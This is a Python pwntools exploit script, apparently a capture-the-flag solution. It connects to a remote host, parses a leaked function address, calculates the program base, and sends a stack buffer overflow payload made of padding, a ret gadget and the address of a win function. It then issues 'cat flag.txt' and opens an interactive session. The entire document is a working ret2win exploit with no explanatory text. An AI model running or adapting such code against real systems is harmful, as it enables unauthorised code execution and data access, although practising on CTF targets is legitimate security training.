#!/usr/bin/env python3
from pwn import *

HOST = "136.115.87.65"
PORT = 31776

WIN_OFF = 0x1189
RET_OFF = 0x101a
OFFSET = 40

# context.log_level = "debug"

io = remote(HOST, PORT)
# io = process("./main")

try:
    line = io.recvline(timeout=3)
except EOFError:
    log.failure("Remote closed connection before sending Key leak. Server/instance is probably down.")
    exit()

if not line:
    log.failure("No leak received. Remote may be buffering stdout or not running correctly.")
    exit()

log.info(f"line = {line!r}")

if b"Key:" not in line:
    log.failure("Unexpected output, not a Key leak.")
    exit()

win = int(line.split(b"Key:")[1].strip(), 16)
base = win - WIN_OFF
ret = base + RET_OFF

log.success(f"win  = {hex(win)}")
log.success(f"base = {hex(base)}")
log.success(f"ret  = {hex(ret)}")

payload = b"A" * OFFSET
payload += p64(ret)
payload += p64(win)

io.sendline(payload)

io.sendline(b"cat flag.txt")
io.interactive()